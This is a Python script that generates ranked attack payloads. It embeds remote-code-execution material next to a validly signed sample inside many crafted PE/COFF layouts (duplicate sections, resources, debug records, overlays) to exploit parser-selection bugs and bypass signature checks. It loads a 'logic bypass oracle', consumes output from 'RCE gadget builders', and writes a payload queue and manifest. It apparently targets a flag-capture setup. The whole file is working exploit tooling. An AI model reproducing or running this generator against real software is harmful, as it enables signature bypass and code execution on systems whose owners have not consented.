#!/usr/bin/env python3
"""Build a compact queue for PE/COFF section and overlay parser differentials."""
from __future__ import annotations

import binascii
import hashlib
import importlib.util
import json
import re
import struct
import sys
import time
from pathlib import Path
from typing import Any

HERE = Path(__file__).resolve().parent
ORACLE = HERE / "live_logic_bypass_oracle.py"
OUT_ROOT = HERE / "inner-pe-coff-payloads"
FILE_ALIGN = 0x200
SECT_ALIGN = 0x1000


def load_oracle():
    spec = importlib.util.spec_from_file_location("live_logic_bypass_oracle", ORACLE)
    mod = importlib.util.module_from_spec(spec)
    sys.modules[spec.name] = mod
    assert spec.loader is not None
    spec.loader.exec_module(mod)
    return mod


def safe(text: str) -> str:
    return re.sub(r"[^A-Za-z0-9_.-]+", "_", text)[:180]


def latest_b64_files() -> list[Path]:
    files: list[Path] = []
    for root_name in ("rce-gadget-output", "manual-minimal-gadget-output"):
        dirs = sorted((HERE / root_name).glob("*/remote_flag"))
        if dirs:
            files.extend(sorted(dirs[-1].glob("*.b64.txt")))
    if not files:
        raise SystemExit("no remote_flag b64 files found; run RCE gadget builders first")
    return files


def outer_hex(inner: bytes) -> bytes:
    return binascii.hexlify(inner)


def align_up(value: int, align: int) -> int:
    return (value + align - 1) // align * align


def pad(data: bytes, align: int) -> bytes:
    return data + b"\x00" * ((align - len(data) % align) % align)


def field_value(name: str, value: bytes, value_mode: str) -> bytes:
    if value_mode == "bare":
        return value
    if value_mode == "lines":
        return name.encode("ascii") + b"=" + value
    if value_mode == "nullsep":
        return name.encode("ascii") + b"\x00" + value
    raise ValueError(f"unknown PE value mode {value_mode}")


def fields_text(fields: list[tuple[str, bytes]], value_mode: str) -> bytes:
    sep = b"\n" if value_mode != "nullsep" else b"\x00"
    return sep.join(field_value(name, value, value_mode) for name, value in fields)


def codeview_blob(text: bytes) -> bytes:
    return b"RSDS" + b"\x11" * 16 + struct.pack("<I", 1) + b"cucumber-farm.pdb\x00" + text


def pe_file(sections: list[tuple[bytes, bytes, int]], overlay: bytes = b"") -> bytes:
    count = len(sections)
    pe_off = 0x80
    opt_size = 0xE0
    headers_size = align_up(pe_off + 4 + 20 + opt_size + 40 * count, FILE_ALIGN)
    raw_ptr = headers_size
    section_headers = bytearray()
    raw_blobs = bytearray()
    virt_addr = SECT_ALIGN

    section_meta = []
    for name, data, chars in sections:
        raw_size = align_up(len(data), FILE_ALIGN)
        section_meta.append((name[:8].ljust(8, b"\x00"), len(data), virt_addr, raw_size, raw_ptr, chars, data))
        raw_ptr += raw_size
        virt_addr += align_up(max(len(data), 1), SECT_ALIGN)

    dos = bytearray(pe_off)
    dos[:2] = b"MZ"
    dos[0x3C:0x40] = struct.pack("<I", pe_off)
    dos[0x40:0x40 + len(b"codex04 cucumber farm\r\n")] = b"codex04 cucumber farm\r\n"
    coff = struct.pack("<HHIIIHH", 0x14C, count, 0xC0DEC0DE, 0, 0, opt_size, 0x010F)
    opt = bytearray(opt_size)
    struct.pack_into("<HBBIII", opt, 0, 0x10B, 14, 0, 0x200, sum(align_up(len(s[1]), FILE_ALIGN) for s in sections), 0)
    struct.pack_into("<III", opt, 16, SECT_ALIGN, SECT_ALIGN, SECT_ALIGN)
    struct.pack_into("<I", opt, 28, 0x400000)
    struct.pack_into("<II", opt, 32, SECT_ALIGN, FILE_ALIGN)
    struct.pack_into("<HHHHHH", opt, 40, 6, 0, 0, 0, 6, 0)
    struct.pack_into("<I", opt, 56, align_up(virt_addr, SECT_ALIGN))
    struct.pack_into("<I", opt, 60, headers_size)
    struct.pack_into("<HH", opt, 68, 3, 0)
    struct.pack_into("<IIIIII", opt, 72, 0x100000, 0x1000, 0x100000, 0x1000, 0, 16)
    for name, virt_size, va, raw_size, ptr, chars, data in section_meta:
        section_headers.extend(struct.pack("<8sIIIIIIHHI", name, virt_size, va, raw_size, ptr, 0, 0, 0, 0, chars))
        raw_blobs.extend(data.ljust(raw_size, b"\x00"))
    headers = bytes(dos) + b"PE\x00\x00" + coff + bytes(opt) + bytes(section_headers)
    return headers.ljust(headers_size, b"\x00") + bytes(raw_blobs) + overlay


def make_pe(container_kind: str, groups: list[list[tuple[str, bytes]]], value_mode: str) -> bytes:
    texts = [fields_text(group, value_mode) for group in groups]
    if container_kind == "rdata_sections":
        sections = [(f".rd{idx}".encode("ascii"), text, 0x40000040) for idx, text in enumerate(texts)]
        return pe_file(sections)
    if container_kind == "duplicate_rdata":
        sections = [(b".rdata", text, 0x40000040) for text in texts]
        return pe_file(sections)
    if container_kind == "rsrc_section":
        sections = [(b".rsrc", b"\x00".join(texts), 0x40000040)]
        return pe_file(sections)
    if container_kind == "debug_codeview":
        sections = [(b".debug", b"".join(codeview_blob(text) for text in texts), 0x42000040)]
        return pe_file(sections)
    if container_kind == "split_rdata_rsrc":
        first = texts[:1]
        rest = texts[1:] or texts[:1]
        return pe_file([(b".rdata", b"\n".join(first), 0x40000040), (b".rsrc", b"\n".join(rest), 0x40000040)])
    if container_kind == "overlay":
        first = texts[:1]
        rest = texts[1:] or texts[:1]
        return pe_file([(b".rdata", b"\n".join(first), 0x40000040)], b"\n".join(rest))
    raise ValueError(f"unknown PE container kind {container_kind}")


def score(rec: dict[str, Any]) -> int:
    variant = str(rec.get("rce_variant", ""))
    pattern = str(rec.get("pattern", ""))
    container_kind = str(rec.get("container_kind", ""))
    value = 0
    if "subprocess_getoutput" in variant:
        value += 180
    if "flagonly" in variant:
        value += 120
    if "noeval" in variant:
        value += 90
    if "manual_noeval" in variant:
        value += 90
    if variant.startswith("p0_"):
        value += 70
    if "_state" in variant:
        value += 35
    if "valid_then_rce" in pattern or "active_next" in pattern or "index_one" in pattern:
        value += 70
    if "rce_then_valid" in pattern:
        value += 35
    if "full_inner" in pattern or "duplicate" in pattern:
        value += 25
    if container_kind in {"rdata_sections", "duplicate_rdata", "split_rdata_rsrc"}:
        value += 18
    value -= int(rec.get("body_len", 0)) // 1200
    return value


def feature_keys(rec: dict[str, Any]) -> list[str]:
    variant = str(rec.get("rce_variant", ""))
    return [
        f"pattern:{rec.get('pattern')}",
        f"fieldset:{rec.get('fieldset')}",
        f"container_kind:{rec.get('container_kind')}",
        f"value_mode:{rec.get('value_mode')}",
        "style:subprocess_getoutput" if "subprocess_getoutput" in variant else "",
        "style:manual" if "manual_noeval" in variant else "",
        "style:p0" if variant.startswith("p0_") else "",
        "style:state" if "_state" in variant else "",
        "style:flagonly" if "flagonly" in variant else "",
    ]


def add_row(rows: list[tuple[str, str, str, str, bytes]], pattern: str, fieldset: str, container_kind: str, value_mode: str, groups: list[list[tuple[str, bytes]]]) -> None:
    rows.append((pattern, fieldset, container_kind, value_mode, make_pe(container_kind, groups, value_mode)))


def make_records(valid_b64: bytes, valid_digest: bytes, rce_b64: bytes) -> list[tuple[str, str, str, str, bytes]]:
    fieldsets = [
        ("save_digest", "Save", "Digest"),
        ("payload_sig", "Payload", "Sig"),
        ("data_hash", "Data", "Hash"),
    ]
    container_kinds = ["rdata_sections", "duplicate_rdata", "rsrc_section", "debug_codeview", "split_rdata_rsrc", "overlay"]
    value_modes = ["bare", "lines", "nullsep"]
    valid_inner = valid_b64 + valid_digest
    rce_inner = rce_b64 + valid_digest
    rows: list[tuple[str, str, str, str, bytes]] = []
    for container_kind in container_kinds:
        for value_mode in value_modes:
            for fieldset, payload_key, digest_key in fieldsets:
                valid_fields = [(payload_key, valid_b64), (digest_key, valid_digest)]
                rce_fields = [(payload_key, rce_b64), (digest_key, valid_digest)]
                add_row(rows, "pe_valid_then_rce_sections", fieldset, container_kind, value_mode, [valid_fields, rce_fields])
                add_row(rows, "pe_rce_then_valid_sections", fieldset, container_kind, value_mode, [rce_fields, valid_fields])
                add_row(rows, "pe_duplicate_fields_valid_then_rce", fieldset, container_kind, value_mode, [[*valid_fields, *rce_fields]])
                add_row(
                    rows,
                    "pe_active_next_split",
                    fieldset,
                    container_kind,
                    value_mode,
                    [[("Current" + payload_key, valid_b64), ("Current" + digest_key, valid_digest)], [("Next" + payload_key, rce_b64), ("Next" + digest_key, valid_digest), ("Active", b"next")]],
                )
                add_row(
                    rows,
                    "pe_index_one_split",
                    fieldset,
                    container_kind,
                    value_mode,
                    [[(payload_key + "0", valid_b64), (digest_key + "0", valid_digest)], [(payload_key + "1", rce_b64), (digest_key + "1", valid_digest), ("ActiveIndex", b"1")]],
                )
            add_row(rows, "pe_full_inner_valid_then_rce_sections", "inner", container_kind, value_mode, [[("Inner", valid_inner)], [("Inner", rce_inner)]])
            add_row(rows, "pe_full_inner_duplicate_valid_then_rce", "inner", container_kind, value_mode, [[("Inner", valid_inner), ("Inner", rce_inner)]])
            add_row(rows, "pe_full_inner_active_next", "inner", container_kind, value_mode, [[("CurrentInner", valid_inner)], [("NextInner", rce_inner), ("Active", b"next")]])
            add_row(rows, "pe_full_inner_index_one", "inner", container_kind, value_mode, [[("Inner0", valid_inner)], [("Inner1", rce_inner), ("ActiveIndex", b"1")]])
    return rows


def main() -> int:
    oracle = load_oracle()
    sample = oracle.SAMPLES[5]
    valid_b64 = sample["b64"].encode("ascii")
    valid_digest = sample["digest"].encode("ascii")

    candidates: list[dict[str, Any]] = []
    for variant_path in latest_b64_files():
        variant_name = variant_path.stem.replace(".b64", "")
        rce_b64 = variant_path.read_bytes().strip()
        for pattern_name, fieldset, container_kind, value_mode, inner in make_records(valid_b64, valid_digest, rce_b64):
            body = outer_hex(inner)
            candidates.append(
                {
                    "label": safe(f"{len(candidates):05d}_pe_coff_{pattern_name}_{fieldset}_{container_kind}_{value_mode}_{variant_name}.bak"),
                    "body": body,
                    "loader_target": "rce_inner_pe_coff",
                    "rce_variant": variant_name,
                    "pattern": pattern_name,
                    "fieldset": fieldset,
                    "container_kind": container_kind,
                    "value_mode": value_mode,
                    "inner_len": len(inner),
                    "body_len": len(body),
                    "body_sha256": hashlib.sha256(body).hexdigest(),
                    "note": "valid signed sample and RCE material are embedded in PE/COFF sections, debug records, resources, and overlays to target parser selection bugs",
                }
            )

    candidates.sort(key=lambda rec: (-score(rec), rec["body_len"], rec["label"]))
    selected: list[dict[str, Any]] = []
    covered = set()
    selected_hashes = set()
    required = {key for rec in candidates for key in feature_keys(rec) if key}
    for rec in candidates:
        rec_hash = rec["body_sha256"]
        if rec_hash in selected_hashes:
            continue
        gain = len({key for key in feature_keys(rec) if key and key not in covered})
        if gain or len(selected) < 64:
            selected.append(rec)
            selected_hashes.add(rec_hash)
            covered.update(key for key in feature_keys(rec) if key)
        if len(selected) >= 96 and covered >= required:
            break
    for rec in candidates:
        if len(selected) >= 96:
            break
        if rec["body_sha256"] in selected_hashes:
            continue
        selected.append(rec)
        selected_hashes.add(rec["body_sha256"])

    out_dir = OUT_ROOT / time.strftime("%Y%m%d-%H%M%S")
    payload_dir = out_dir / "payloads"
    payload_dir.mkdir(parents=True, exist_ok=True)
    manifest_rows = []
    for idx, rec in enumerate(selected, 1):
        dst = payload_dir / rec["label"]
        dst.write_bytes(rec.pop("body"))
        rec["inner_pe_coff_rank"] = idx
        rec["inner_pe_coff_score"] = score(rec)
        rec["selected_file"] = str(dst.relative_to(HERE))
        manifest_rows.append(rec)

    counts: dict[str, dict[str, int]] = {"patterns": {}, "fieldsets": {}, "container_kinds": {}, "value_modes": {}, "variants": {}}
    for rec in manifest_rows:
        for bucket, key_name in (
            ("patterns", str(rec.get("pattern"))),
            ("fieldsets", str(rec.get("fieldset"))),
            ("container_kinds", str(rec.get("container_kind"))),
            ("value_modes", str(rec.get("value_mode"))),
            ("variants", str(rec.get("rce_variant"))),
        ):
            counts[bucket][key_name] = counts[bucket].get(key_name, 0) + 1

    manifest = {
        "sample_id": sample["id"],
        "sample_digest": sample["digest"],
        "candidate_count": len(candidates),
        "selected_count": len(manifest_rows),
        "coverage_feature_count": len(covered),
        "required_feature_count": len(required),
        "counts": counts,
        "selected": manifest_rows,
    }
    (out_dir / "manifest.json").write_text(json.dumps(manifest, ensure_ascii=False, indent=2, sort_keys=True), encoding="utf-8")
    print(json.dumps(manifest, ensure_ascii=False, indent=2, sort_keys=True))
    return 0 if manifest_rows else 1


if __name__ == "__main__":
    raise SystemExit(main())
